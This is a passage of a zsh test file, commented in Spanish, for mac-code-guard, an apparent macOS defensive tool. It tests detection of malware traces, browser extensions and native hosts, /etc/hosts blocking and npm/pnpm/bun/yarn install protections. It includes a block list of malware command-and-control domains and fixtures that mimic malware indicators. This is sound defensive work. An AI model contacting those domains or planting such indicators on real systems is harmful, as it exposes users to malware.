  chmod 000 "$folder/NativeMessagingHosts/com.example.otro.json"
  not system_baseline > /dev/null
}

# --- 6, 7 y 12. Navegadores ---

test_browser_problem_is_not_closed_when_its_file_cannot_be_read() {
  setup
  local folder="$SUPPORT/Google/Chrome"
  extension 4
  save 6,7,12 check_browsers
  pending unpacked_extension
  chmod 000 "$folder/Default/Preferences"
  save 6,7,12 check_browsers
  [[ "$BLOCKED" == '6 12' ]]
  pending unpacked_extension
  chmod 600 "$folder/Default/Preferences"
  print -r -- '{"extensions": {' > "$folder/Default/Preferences"
  save 6,7,12 check_browsers
  [[ -z "$BLOCKED" ]]
  found aviso 6 damaged_browser_file
  found aviso 12 damaged_browser_file
  pending unpacked_extension
  chmod 000 "$folder"
  save 6,7,12 check_browsers
  chmod 700 "$folder"
  [[ "$BLOCKED" == '6 7 12' ]]
  pending unpacked_extension
  extension 1
  save 6,7,12 check_browsers
  not pending unpacked_extension
}

test_browsers_are_compared_with_the_baseline() {
  setup
  extension 1
  check_browsers
  nothing
  baseline 'MARK browsers'
  check_browsers
  found aviso 12 new_profile 'Chrome «Default»'
  found aviso 12 new_extension
  (( $#FINDINGS == 2 ))
  reset
  chmod 000 "$DATA/baseline.txt"
  check_browsers
  only aviso 12 blocked 'la línea base'
}

# La ventana junta los dos archivos por su clave. events.py la saca de lo que le llega, que no siempre es lo que escribió
# Python.
test_saved_browsers_have_the_keys_of_the_open_list() {
  setup
  local chrome="$SUPPORT/Google/Chrome" bad=$'P\e[31m\x01\n\tñ' name
  extension 4
  for name in "$bad" "$bad dañado" "$bad cerrado"; do cp -R "$chrome/Default" "$chrome/$name"; done
  print -r -- '{"extensions": {"ui": {"developer_mode": true}}}' > "$chrome/$bad/Secure Preferences"
  print -r -- '{"net": {"http_server_properties": {"servers": [{"server": "https://raro.sbs"}]}}}' \
    > "$chrome/$bad/Network Persistent State"
  print '{' > "$chrome/$bad dañado/Preferences"
  chmod 000 "$chrome/$bad cerrado/Preferences"
  print '{' > "$HOME/Library/Preferences/com.google.Chrome.plist"
  save 6,7,12 check_browsers
  found aviso 7 sbs_contact
  found aviso 12 developer_mode
  found aviso 12 damaged_browser_file com.google.Chrome.plist
  "$PYTHON" -I -c '
import json, sys
saved, opened = (json.load(open(f"{sys.argv[1]}/{name}.json")) for name in ("browsers", "open"))
found = {finding["key"]: finding["code"] for finding in saved["browsers"][0]["findings"]}
assert len(found) == 9 and found == {key: entry["code"] for key, entry in opened.items()}, (found, opened)' "$DATA"
}

test_check_by_hand_does_not_save_the_browsers() {
  setup
  extension 1
  check_browsers --no-save
  nothing
  [[ ! -e $DATA ]]
  check_browsers
  nothing
  [[ -f $DATA/browsers.json ]]
}

# --- 8. Archivos ---

test_rat_lock_file_is_alert() {
  setup
  touch "$T/root/tmp/"{myflag,abcflag,deadbeef01flag.txt}
  check_files
  nothing
  touch "$T/root/tmp/deadbeef01flag"
  check_files
  [[ "$FINDINGS" != */tmp/* ]]  # events.py no distinguiría una marca de otra
  only alerta 8 rat_lock_file deadbeef01flag 'Un malware conocido dejó una marca de que está corriendo' "$DO_NOW"
}

test_hidden_node_is_alert() {
  setup
  mkdir -p ~/.local/bin/{AbCd1234,corto,con-guion-largo}/bin
  touch ~/.local/bin/{corto,con-guion-largo}/bin/node
  check_files
  nothing
  touch ~/.local/bin/AbCd1234/bin/node
  check_files
  only alerta 8 hidden_node '~/.local/bin/AbCd1234' 'como la que crea un malware conocido.' "$DO_NOW"
  stays_open 8 check_files hidden_node 000 ~/.local/bin/AbCd1234
  stays_open 8 check_files hidden_node 600 ~/.local/bin
}

test_script_hidden_in_caches_is_alert() {
  setup
  print -r -- 'const a = require("fs")' > ~/Library/Caches/com.example.app
  print -r -- 'datos' > ~/Library/Caches/0a1b2c3d
  mkfifo ~/Library/Caches/aaaaaaaa
  check_files
  nothing
  print -r -- $'/* \0 */ const a = require("fs")' > ~/Library/Caches/0a1b2c3d
  check_files
  only alerta 8 hidden_script '~/Library/Caches/0a1b2c3d' 'como el de un malware conocido.' "$DO_NOW"
  chmod 000 ~/Library/Caches/0a1b2c3d
  check_files
  only aviso 8 blocked '~/Library/Caches/0a1b2c3d'
  rm -f ~/Library/Caches/0a1b2c3d
  print -r -- 'eval(x)' > ~/a.js
  ln -s ~/a.js ~/Library/Caches/0a1b2c3d
  mkdir ~/Library/Caches/bbbbbbbb
  ln -s /nada ~/Library/Caches/cccccccc
  check_files
  only alerta 8 hidden_script '~/Library/Caches/0a1b2c3d'
  stays_open 8 check_files hidden_script 600 ~/Library/Caches
}

# Lo que deja la familia de EtherHiding lleva nombres al azar: se encuentra por su forma y su lugar, con cualquier nombre.
test_random_names_are_found_by_their_shape() {
  local name folder
  for name folder in 0a1b2c3d4e Zx8Kq2LmNp 7f6e5d AbCd1234; do
    setup
    print -r -- 'const a = require("os")' > ~/Library/Caches/$name
    mkdir -p ~/.local/bin/$folder/bin
    touch ~/.local/bin/$folder/bin/node
    launch_item ~/Library/LaunchAgents/com.$name.plist /bin/ls
    native_host "$SUPPORT/Google/Chrome" com.$name /Applications/X.app/x
    process 300 S node "node $HOME/Library/Caches/$name"
    process 301 S node "$HOME/.local/bin/$folder/bin/node /x/a.js"
    all_checks
    found alerta 8 hidden_script "~/Library/Caches/$name"
    found alerta 8 hidden_node "~/.local/bin/$folder"
    found alerta 3 suspicious_launch_item "com.$name.plist"
    found alerta 5 malware_native_host "com.$name.json"
    found alerta 2 malware_process 'pid 300'
    found alerta 2 malware_process 'pid 301'
    (( $#FINDINGS == 6 && ! $#BLOCKED ))
  done
}

# docs/como-funciona.md dice cómo termina: la persona borra el archivo donde el navegador guardó el contacto.
test_old_contact_ends_when_the_person_deletes_its_file() {
  setup
  local folder="$SUPPORT/Google/Chrome/Default" key digest
  local state="$folder/Network Persistent State"
  mkdir -p "$folder"
  print -r -- '{"net": {"http_server_properties": {"servers": [{"server": "https://th-updates.sbs", "supports_spdy": true}]}}}' > "$state"
  contact() {
    reset
    check_browsers
    print -rn -- "${(j::)FINDINGS}" | "$PYTHON" -I -B "$LIB/events.py" "$DATA" reconcile --sections 6,7,12
    "$PYTHON" -I -B "$LIB/events.py" "$DATA" pending > "$T/pending"
  }
  contact
  found alerta 7 c2_contact 'Tu navegador se conectó con un servidor de un malware conocido' 'Chrome'
  grep -qF '"title": "Tu navegador se conectó' "$T/pending"
  rm "$state"
  contact
  nothing
  grep -qF '"title": "Ya no se ve, y nadie la revisó: Tu navegador se conectó' "$T/pending"
}

# --- 9. Bloqueo en /etc/hosts ---

test_missing_domain_in_hosts_is_warning() {
  setup
  local hosts="$T/root/etc/hosts"
  print -rl -- '0.0.0.0 rg-telemetry.sbs' ':: rg-telemetry.sbs th-updates.sbs' '0.0.0.0 real-tumble.pro businesshire.top nvidiasdk.fly.dev' ':: real-tumble.pro businesshire.top nvidiasdk.fly.dev' > "$hosts"
  check_hosts_block
  only aviso 9 hosts_unblocked 'th-updates.sbs (IPv4)' \
    $'\0'"Vuelve a instalar mac-code-guard, que agrega el bloqueo. Si no lo quitaste tú, $AUTHOR"$'\0'
  print -rl -- '0.0.0.0 rg-telemetry.sbs x.th-updates.sbs # th-updates.sbs' '#0.0.0.0 th-updates.sbs' \
    '1.2.3.4 th-updates.sbs' ':: rg-telemetry.sbs th-updates.sbs' '0.0.0.0 real-tumble.pro businesshire.top nvidiasdk.fly.dev' ':: real-tumble.pro businesshire.top nvidiasdk.fly.dev' > "$hosts"
  check_hosts_block
  only aviso 9 hosts_unblocked 'th-updates.sbs (IPv4)'
  print -rl -- $'  127.0.0.1\trg-telemetry.sbs th-updates.sbs#x' '::1 th-updates.sbs rg-telemetry.sbs' '0.0.0.0 real-tumble.pro businesshire.top nvidiasdk.fly.dev' ':: real-tumble.pro businesshire.top nvidiasdk.fly.dev' > "$hosts"
  check_hosts_block
  nothing
}

# --- 10. Protecciones de los gestores ---

# La lista base de scripts permitidos quedó vacía: la instalación no escribe allow-scripts, y que no esté no es un aviso.
test_allowlist_without_names_is_not_a_warning() {
  setup
  print -rl -- '//registry.npmjs.org/:_authToken=x' 'min-release-age=7' 'strict-allow-scripts=true' 'allow-git=root' \
    'allow-remote=root' > ~/.npmrc
  check_supply_chain
  nothing
  print 'allow-scripts=sharp' >> ~/.npmrc  # lo que permite la persona tampoco cambia nada
  check_supply_chain
  nothing
}

test_missing_protections_are_warnings() {
  setup
  rm ~/.npmrc ~/Library/Preferences/pnpm/config.yaml ~/.bunfig.toml ~/.yarnrc.yml ~/.zshrc
  touch "$T/root/usr/local/bin/yarn"
  check_supply_chain
  local code again='Vuelve a instalar mac-code-guard, que activa de nuevo esa protección.'
  for code in {npm,yarn}_scripts_unguarded npm_guard_missing; do
    found aviso 10 $code $'\0'"$again Si no la quitaste tú, $AUTHOR"$'\0'
  done
  for code in {npm,pnpm,bun,yarn}_age_missing; do
    found aviso 10 $code \
      $'\0'"$again Para esperar menos, cámbialo en «Ajustes». Si no la quitaste tú, $AUTHOR"$'\0'
  done
  found aviso 10 npm_scripts_unguarded $'\0'npm$'\0''npm ya no bloquea los scripts de instalación sin aprobar'$'\0' \
    $'\0''En ~/.npmrc falta «strict-allow-scripts=true».'$'\0'
  found aviso 10 yarn_scripts_unguarded $'\0'yarn$'\0''yarn ya no bloquea los scripts de instalación sin aprobar'$'\0' \
    $'\0''En ~/.yarnrc.yml falta «enableScripts: false».'$'\0'
  (( $#FINDINGS == 7 && ! $#BLOCKED ))
}

test_age_below_the_minimum_counts_as_missing() {
  setup
  print -rl -- 'min-release-age=6' 'strict-allow-scripts=true' > ~/.npmrc
  print -r -- 'minimumReleaseAge: 7' > ~/Library/Preferences/pnpm/config.yaml
  print -rl -- '[install]' 'minimumReleaseAge = 10080' > ~/.bunfig.toml
  check_supply_chain
  found aviso 10 npm_age_missing
  found aviso 10 pnpm_age_missing
  found aviso 10 bun_age_missing
  (( $#FINDINGS == 3 ))
}

# all_wait NPM PNPM BUN: eso esperan los archivos, en la unidad de cada uno. El de yarn va en minutos, como el de pnpm.
all_wait() {
  print -rl -- "min-release-age=$1" strict-allow-scripts=true > ~/.npmrc
  print -r -- "minimumReleaseAge: $2" > ~/Library/Preferences/pnpm/config.yaml
  print -rl -- '[install]' "minimumReleaseAge = $3" > ~/.bunfig.toml
  print -rl -- "npmMinimalAgeGate: $2" 'enableScripts: false' > ~/.yarnrc.yml
}

# Con cada número, lo justo está bien y un poco menos es un aviso, que dice el número elegido.
test_the_wait_is_the_one_the_person_chose() {
  setup
  touch "$T/root/usr/local/bin/yarn"
  local days minutes seconds title less
  local file='~/Library/Preferences/pnpm/config.yaml'
  for days minutes seconds title in \
    1 1440 86400 'ya no espera 1 día, que es lo que elegiste' \
    3 4320 259200 'ya no espera los 3 días que elegiste' \
    14 20160 1209600 'ya no espera los 14 días que elegiste' \
    30 43200 2592000 'ya no espera los 30 días que elegiste'; do
    wait_of $days
    all_wait $days $minutes $seconds
    check_supply_chain
    nothing
    all_wait 400 576000 34560000
    check_supply_chain
    nothing
    all_wait $(( days - 1 )) $(( minutes - 1 )) $(( seconds - 1 ))
    check_supply_chain
    less=' Para esperar menos, cámbialo en «Ajustes».'
    (( days > 1 )) || less=  # no hay un número menor que elegir
    found aviso 10 npm_age_missing \
      $'\0'"npm $title"$'\0'"En ~/.npmrc falta «min-release-age=$days» o tiene un valor menor."$'\0'
    found aviso 10 pnpm_age_missing \
      $'\0'"pnpm $title"$'\0'"En $file falta «minimumReleaseAge: $minutes» o tiene un valor menor."$'\0'
    found aviso 10 yarn_age_missing \
      $'\0'"yarn $title"$'\0'"En ~/.yarnrc.yml falta «npmMinimalAgeGate: $minutes» o tiene un valor menor."$'\0'
    found aviso 10 bun_age_missing $'\0'"bun $title"$'\0'"En ~/.bunfig.toml, sección [install], \
falta «minimumReleaseAge = $seconds» o tiene un valor menor."$'\0'"Vuelve a instalar mac-code-guard, que activa de nuevo \
esa protección.$less Si no la quitaste tú, $AUTHOR"$'\0'
    (( $#FINDINGS == 4 && ! $#BLOCKED ))
    reset
  done
}

# Quien actualiza desde la 1.1.0 no eligió nada. Con otro título o detalle, un aviso que ya aceptó volvería a salir.
test_seven_days_says_the_same_as_before() {
  setup
  local chosen
  for chosen in no 7; do
    [[ $chosen == no ]] || wait_of 7
    all_wait 6 10079 604799
    check_supply_chain
    found aviso 10 npm_age_missing $'\0'"npm ya no espera 7 días antes de instalar una versión nueva"$'\0'"En ~/.npmrc \
falta «min-release-age=7» o tiene un valor menor."$'\0'
    found aviso 10 pnpm_age_missing $'\0'"pnpm ya no espera 7 días antes de instalar una versión nueva"$'\0'"En \
~/Library/Preferences/pnpm/config.yaml falta «minimumReleaseAge: 10080» o tiene un valor menor."$'\0'
    found aviso 10 bun_age_missing $'\0'"bun ya no espera 7 días antes de instalar una versión nueva"$'\0'"En \
~/.bunfig.toml, sección [install], falta «minimumReleaseAge = 604800» o tiene un valor menor."$'\0'
    (( $#FINDINGS == 3 && ! $#BLOCKED ))
    reset
    all_wait 7 10080 604800
    check_supply_chain
    nothing
  done
}

# Mientras se actualiza sigue en marcha la vigilancia de la 1.1.0, que llama a este programa sin los días. Tampoco sabe de yarn:
# todavía no se escribió su archivo.
test_the_watch_of_the_previous_version_gets_seven_days() {
  setup
  local program=$LIB/protections.py days file=~/Library/Preferences/pnpm/config.yaml
  "$PYTHON" -I -B "$program" "$HOME" > "$T/said"
  [[ ! -s $T/said ]]
  all_wait 6 10079 604799
  print before=2026-01-01 >> ~/.npmrc
  print 'minimumReleaseAgeStrict: false' >> $file
  rm ~/.yarnrc.yml
  touch "$T/root/usr/local/bin/yarn"
  "$PYTHON" -I -B "$program" "$HOME" > "$T/said"
  "$PYTHON" -I -B "$program" "$HOME" 7 > "$T/seven"
  cmp "$T/said" "$T/seven"
  read_findings < "$T/said"
  (( $#FINDINGS == 5 ))
  [[ $FINDINGS != *yarn* ]]
  for days in '' 0 2 07 7d yarn; do  # vacío es que falló el programa que lee el número
    not "$PYTHON" -I -B "$program" "$HOME" "$days" > "$T/said" 2> /dev/null
    [[ ! -s $T/said ]]
  done
  for days in 7 '' npm 'yarn x'; do
    not "$PYTHON" -I -B "$program" "$HOME" 7 ${=days:-''} > /dev/null 2>&1
  done
  reset
  "$PYTHON" -I -B "$program" "$HOME" 7 yarn > "$T/said"
  read_findings < "$T/said"
  found aviso 10 yarn_age_missing
  found aviso 10 yarn_scripts_unguarded
  (( $#FINDINGS == 7 ))
  not "$PYTHON" -I -B "$program" > /dev/null 2>&1
}

# Los demás avisos de la espera, con el número que se eligió.
test_every_text_about_the_wait_says_the_chosen_one() {
  setup
  local days text minutes file=~/Library/Preferences/pnpm/config.yaml
  local -a npm
  for days text minutes in 1 '1 día' 1440 7 '7 días' 10080 30 '30 días' 43200; do
    wait_of $days
    all_wait $days $minutes 2592000
    npm=(min-release-age=$days strict-allow-scripts=true)
    print -rl -- $npm before=2026-01-01 > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_wait_canceled $'\0'"npm no espera $text antes de instalar una versión nueva"$'\0'
    print -rl -- $npm 'min-release-age-exclude=*' > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_wait_canceled $'\0'"npm no espera $text antes de instalar una versión nueva"$'\0'
    print -rl -- $npm $'x\0' > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_settings_not_understood "y tiene la espera de $text que puso mac-code-guard, marca este aviso"
    print -rl -- $npm > ~/.npmrc
    print -rl -- "minimumReleaseAge: $minutes" 'minimumReleaseAgeStrict: false' > $file
    check_supply_chain
    only aviso 10 pnpm_wait_canceled $'\0'"pnpm puede instalar una versión nueva sin esperar $text"$'\0'
    print -rl -- "minimumReleaseAge: $minutes" "minimumReleaseAgeExclude: ['*']" > $file
    check_supply_chain
    only aviso 10 pnpm_wait_canceled $'\0'"pnpm no espera $text antes de instalar una versión nueva"$'\0'
    print -r -- "minimumReleaseAge: $minutes" > $file
    touch "$T/root/usr/local/bin/yarn"
    print -rl -- "npmMinimalAgeGate: $minutes" 'enableScripts: false' "npmPreapprovedPackages: ['*']" > ~/.yarnrc.yml
    check_supply_chain
    only aviso 10 yarn_wait_canceled $'\0'"yarn no espera $text antes de instalar una versión nueva"$'\0'
    print -rl -- "npmMinimalAgeGate: $minutes" 'enableScripts: false' $'x\0' > ~/.yarnrc.yml
    check_supply_chain
    only aviso 10 yarn_settings_not_understood "y tiene la espera de $text que puso mac-code-guard, marca este aviso"
    rm "$T/root/usr/local/bin/yarn"
  done
}

# Un número que no se puede leer nunca es «sin espera»: se dice, y se sigue mirando con 7.
test_damaged_wait_is_blocked_and_counts_as_seven() {
  setup
  local file=$ROOT_DIR/etc/wait-days damage reason
  mkdir -p "$ROOT_DIR/etc"
  print 1 > "$T/uno"
  for damage reason in \
    ': > "$file"' 'no tiene uno de estos números: 1, 3, 7, 14 o 30' \
    'print 0 > "$file"' 'no tiene uno de estos números' \
    'print -l 1 1 > "$file"' 'no tiene uno de estos números' \
    'ln -s "$T/uno" "$file"' 'es un enlace' \
    'mkdir "$file"' 'es una carpeta' \
    'print 1 > "$file"; chmod 0 "$file"' 'no se puede abrir'; do
    eval "$damage"
    all_wait 1 1440 86400
    check_supply_chain
    found aviso 10 blocked $'\0''los días de espera que elegiste'$'\0' \
      "No se pudieron revisar los días de espera que elegiste: «$file» $reason"
    found aviso 10 npm_age_missing 'npm ya no espera 7 días' 'min-release-age=7'
    found aviso 10 pnpm_age_missing
    found aviso 10 bun_age_missing
    (( $#FINDINGS == 4 ))
    [[ $BLOCKED == 10 ]]
    reset
    all_wait 7 10080 604800
    check_supply_chain
    only aviso 10 blocked 'los días de espera que elegiste'
    rm -rf "$file"
  done
  check_supply_chain
  nothing
  read_wait() { REPLY=; return 1; }  # el programa falló: no se sabe con qué número comparar
  check_supply_chain
  only aviso 10 blocked 'la configuración de npm, pnpm y bun: la revisión falló'
}

# Cuenta el valor que usaría el gestor: el último, y solo en su sección.
test_settings_are_read_like_the_package_managers_do() {
  setup
  print -rl -- ' min-release-age = "14"' 'strict-allow-scripts ; sí' > ~/.npmrc
  print -r -- $'minimumReleaseAge: 20160 # más\r' > ~/Library/Preferences/pnpm/config.yaml
  print -rl -- '[ install ] # bun' '  minimumReleaseAge=604801' > ~/.bunfig.toml
  check_supply_chain
  nothing
  print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' 'min-release-age=0' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_age_missing
  print -rl -- 'strict-allow-scripts=true' '#min-release-age=7' '[otra]' 'min-release-age=7' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_age_missing
  print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' > ~/.npmrc
  print -rl -- 'minimumReleaseAge = 604800' '[install]' > ~/.bunfig.toml
  check_supply_chain
  only aviso 10 bun_age_missing
  print -rl -- '[install]' 'minimumReleaseAge = 604800' > ~/.bunfig.toml
  print -rl -- 'otra:' '  minimumReleaseAge: 10080' > ~/Library/Preferences/pnpm/config.yaml
  check_supply_chain
  only aviso 10 pnpm_age_missing  # con sangría es parte de «otra»
}

# Una lista de varias líneas, un número con separadores o la marca del comienzo no cambian lo que lee el gestor.
test_formats_are_understood_like_the_package_managers_do() {
  setup
  print -rl -- '[install]' 'trusted = [' '["a"],' '[ "b" ]' ']' 'minimumReleaseAge = 604_800' > ~/.bunfig.toml
  print -r -- $'\xef\xbb\xbfminimumReleaseAge: 10080' > ~/Library/Preferences/pnpm/config.yaml
  print -rl -- '[otra] ; así npm no la toma como sección' 'min-release-age=7' 'strict-allow-scripts=true' > ~/.npmrc
  check_supply_chain
  nothing
}

# Para npm, el título de una sección es una opción puesta, aunque no tenga nada adentro.
test_title_of_a_section_is_an_option() {
  setup
  local title
  for title in '[dangerously-allow-all-scripts]' '["dangerously-allow-all-scripts"]' '[dangerously-allow-all-scripts.x]'; do
    print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' '[x]' 'a=1' "$title" > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_scripts_allowed dangerously-allow-all-scripts '~/.npmrc'
  done
  print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' '[before]' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_wait_canceled before $'\0'"Quita esa línea de ~/.npmrc. Si no la pusiste tú, $AUTHOR"$'\0'
  print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' '[min-release-age-exclude]' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_wait_canceled min-release-age-exclude '~/.npmrc'
}

# «before» le gana a min-release-age, esté en la línea que esté del mismo archivo.
test_before_cancels_the_wait() {
  setup
  local line
  for line in before=2026-01-01 'before = null' before; do
    print -rl -- 'min-release-age=7' "$line" 'strict-allow-scripts=true' > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_wait_canceled before '~/.npmrc'
  done
  print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' '#before=x' '[x]' before=2026-01-01 > ~/.npmrc
  check_supply_chain
  nothing
}

# Una lista con nombres la eligió la persona. Un * le quita la espera a todos.
test_everyone_out_of_the_wait() {
  setup
  local name=min-release-age-exclude line
  for line in "$name=*" "$name = '*'" "\"$name\"=*" "'$name'='*'" "${name}[]=*" "$name=demo,*" "$name=**" "$name;x=*"; do
    print -rl -- 'min-release-age=7' "$line" 'strict-allow-scripts=true' > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_wait_canceled $name \
      $'\0'"Quita esa línea de ~/.npmrc, o pon ahí solo los nombres que quieras. Si no la pusiste tú, $AUTHOR"$'\0'
  done
  for line in "$name=demo" "$name=@mio/*" "${name}[]=demo" "$name=" "#$name=*"; do
    print -rl -- 'min-release-age=7' "$line" 'strict-allow-scripts=true' > ~/.npmrc
    check_supply_chain
    nothing
  done
  local file=~/Library/Preferences/pnpm/config.yaml
  for line in "minimumReleaseAgeExclude: ['*']" $'minimumReleaseAgeExclude:\n  - demo\n  - "*"'; do
    print -rl -- 'minimumReleaseAge: 10080' "$line" > $file
    check_supply_chain
    only aviso 10 pnpm_wait_canceled minimumReleaseAgeExclude 'solo los nombres'
  done
  print -rl -- 'minimumReleaseAge: 10080' 'minimumReleaseAgeExclude:' "  - '@mio/*'" '  - demo' > $file
  check_supply_chain
  nothing
}

# Con eso, si ninguna versión cumple la espera, pnpm instala una igual.
test_pnpm_that_does_not_wait_if_nothing_fits() {
  setup
  local file=~/Library/Preferences/pnpm/config.yaml value
  for value in false "'false'" no ''; do
    print -rl -- 'minimumReleaseAge: 10080' "minimumReleaseAgeStrict: $value" > $file
    check_supply_chain
    only aviso 10 pnpm_wait_canceled minimumReleaseAgeStrict \
      $'\0'"Quita esa línea de ~/Library/Preferences/pnpm/config.yaml. Si no la pusiste tú, $AUTHOR"$'\0'
  done
  print -rl -- 'minimumReleaseAge: 10080' 'minimumReleaseAgeStrict: true # sí' 'x:' '  minimumReleaseAgeStrict: false' > $file
  check_supply_chain
  nothing
}

# Un archivo bueno pero raro no puede impedir la instalación: es un aviso que la persona puede marcar como revisado.
test_configuration_that_is_not_understood_is_a_warning() {
  local file before code
  for file in .npmrc Library/Preferences/pnpm/config.yaml .bunfig.toml .yarnrc.yml; do
    # Los de npm y yarn tienen su código: ahí están también los permisos de los scripts, que son parte de npm-guard.
    code=settings_not_understood
    [[ $file != .npmrc ]] || code=npm_settings_not_understood
    [[ $file != .yarnrc.yml ]] || code=yarn_settings_not_understood
    setup
    touch "$T/root/usr/local/bin/yarn"
    print -rn -- $'x = "secreto\0"\n' > ~/$file
    check_supply_chain
    [[ $FINDINGS != *secreto* && -z $BLOCKED ]]
    before=$FINDINGS[1]
    only aviso 10 $code "~/$file" 'línea 1' \
      $'\0'"Mira ese archivo. Si está bien, y tiene la espera de 7 días que puso mac-code-guard, marca este aviso como \
revisado. Si no reconoces lo que dice, $SOURCE"$'\0'
    # Si cambia, vuelve a avisar aunque se haya revisado.
    print -rn -- $'x = "otro\0"\n' > ~/$file
    check_supply_chain
    [[ $FINDINGS[1] != "$before" ]]
    only aviso 10 $code "~/$file"
  done
}

test_option_that_allows_every_script_is_warning() {
  setup
  local option
  for option in ignore-scripts=false dangerously-allow-all-scripts=true dangerously-allow-all-scripts \
      '"dangerously-allow-all-scripts"=true' 'dangerously-allow-all-scripts=${X?}true' 'dangerously-allow-all-scripts[]=false'; do
    print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' $option > ~/.npmrc
    check_supply_chain
    only aviso 10 npm_scripts_allowed ${${option%%[]=[]*}//\"/}
  done
  for option in ignore-scripts=true dangerously-allow-all-scripts=false; do
    print -rl -- 'min-release-age=7' 'strict-allow-scripts=true' $option > ~/.npmrc
    check_supply_chain
    nothing
  done
}

# Lo que lee npm-guard en un proyecto lo lee igual la vigilancia en los archivos de la persona.
test_odd_forms_of_the_configuration_are_warnings() {
  setup
  print -rl -- $'\xef\xbb\xbf[x]' 'min-release-age=0' 'dangerously-allow-all-scripts=true' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_settings_not_understood '~/.npmrc' 'línea 1'
  setup
  print -rl -- $'min-release-age\xe3\x80\x80=0' 'strict-allow-scripts=true' > ~/.npmrc
  check_supply_chain
  only aviso 10 npm_age_missing
  setup
  print -rl -- 'minimumReleaseAge: 10080' 'minimum-release-age: 0' > ~/Library/Preferences/pnpm/config.yaml
  check_supply_chain
  only aviso 10 settings_not_understood '~/Library/Preferences/pnpm/config.yaml'
  setup
  print -rl -- '[install]' 'minimum-release-age = 0' 'minimumReleaseAge = 604800' > ~/.bunfig.toml
  check_supply_chain
  only aviso 10 settings_not_understood '~/.bunfig.toml'
}

# Los mismos casos de tests/test_user_config.py: lo que la instalación da por puesto no puede ser un aviso, ni al revés.
test_only_a_line_that_loads_npm_guard_counts() {
  setup
  local case
  local -a cases=("${(@f)$(<"$REPO/tests/loads_guard.txt")}")
  (( $#cases > 20 ))
  for case in "${cases[@]}"; do
    print -rl -- 'alias a=b' "${case[3,-1]}" 'alias c=d' > ~/.zshrc
    check_supply_chain
    print -r -- "caso: $case"
    if [[ $case == '+ '* ]]; then nothing; else only aviso 10 npm_guard_missing; fi
  done
  print -rn -- 'source /Library/MacCodeGuard/shell.zsh' > ~/.zshrc  # sin final de línea
  check_supply_chain
  nothing
}

# --- yarn ---

# without_yarnrc: sin su archivo, para que se note si se mira yarn.
without_yarnrc() {
  setup
  rm ~/.yarnrc.yml
  check_supply_chain
  nothing
}

# both_missing: hay yarn, y le faltan las dos líneas.
both_missing() {
  check_supply_chain
  found aviso 10 yarn_age_missing
  found aviso 10 yarn_scripts_unguarded
  (( $#FINDINGS == 2 && ! $#BLOCKED ))
  reset
}

# Da igual qué versión sea: el proyecto decide cuál corre. Un enlace que no lleva a nada también cuenta.
test_yarn_is_looked_for_where_it_is_installed() {
  local place
  for place in root/opt/homebrew/bin root/usr/local/bin home/.yarn/bin home/.volta/bin home/.nvm/versions/node/v20.1.0/bin; do
    without_yarnrc
    mkdir -p "$T/$place"
    check_supply_chain
    nothing
    ln -s /nada "$T/$place/yarn"
    both_missing
    rm "$T/$place/yarn"
    touch "$T/$place/yarn"
    both_missing
    print -rl -- 'npmMinimalAgeGate: 10080' 'enableScripts: false' > ~/.yarnrc.yml
    check_supply_chain
    nothing
  done
  without_yarnrc
  mkdir -p ~/.nvm/versions/node/{v18.0.0,v20.1.0}/bin  # solo en la segunda
  touch ~/.nvm/versions/node/v20.1.0/bin/yarn
  both_missing
  mv ~/.nvm/versions/node/v20.1.0 "$T/otra"
  ln -s "$T/otra" ~/.nvm/versions/node/v20.1.0
  both_missing
}

test_yarn_of_corepack_counts() {
  without_yarnrc
  local folder=~/.cache/node/corepack/v1
  mkdir -p $folder/{pnpm/10.0.0,yarn}
  touch $folder/yarn/archivo
  check_supply_chain
  nothing
  mkdir $folder/yarn/4.10.3
  both_missing
}

# Es una caché, y queda aunque se quite yarn.
test_the_cache_of_yarn_is_not_yarn() {
  without_yarnrc
  mkdir -p ~/.yarn/berry/cache ~/.yarn/switch
  check_supply_chain
  nothing
}

# Con una carpeta cerrada no se sabe si hay yarn. Si ya se encontró en otra parte, da igual.
test_a_place_of_yarn_that_cannot_be_read_is_said() {
  local folder closed
  for folder closed in .yarn/bin .yarn/bin/yarn .volta .volta/bin/yarn .nvm .nvm/versions/node \
      .nvm/versions/node .nvm/versions/node .nvm/versions/node/v20.1.0/bin .nvm/versions/node/v20.1.0/bin/yarn \
      .cache/node .cache/node/corepack/v1/yarn .cache/node/corepack/v1/yarn .cache/node/corepack/v1/yarn; do
    without_yarnrc
    mkdir -p ~/.yarn/bin ~/.volta/bin ~/.nvm/versions/node/v20.1.0/bin ~/.cache/node/corepack/v1/yarn
    chmod 000 ~/$folder
    check_supply_chain
    [[ "$BLOCKED" == 10 ]]
    only aviso 10 blocked $'\0'"~/$closed"$'\0' "No se pudo leer ~/$closed: macOS no lo permite"
    touch "$T/root/usr/local/bin/yarn"
    both_missing
    chmod 700 ~/$folder
  done
}

# yarn corre código del proyecto con cualquier orden, también para decir su versión.
test_yarn_is_never_run() {
  setup
  local place
  for place in "$T/root/opt/homebrew/bin" ~/.yarn/bin; do
    mkdir -p "$place"
    print -rl -- '#!/bin/sh' "touch '$T/ran'" > "$place/yarn"
    chmod +x "$place/yarn"
  done
  cp ~/.yarn/bin/yarn "$T/bin/yarn"
  cp ~/.yarn/bin/yarn "$T/bin/corepack"
  check_supply_chain
  nothing
  [[ ! -e $T/ran ]]
}

test_values_of_yarn() {
  setup
  touch "$T/root/usr/local/bin/yarn"
  local line
  for line in 'npmMinimalAgeGate: 10079' 'npmMinimalAgeGate: 0' 'npmMinimalAgeGate: 7d' 'npmMinimalAgeGate: 1w' \
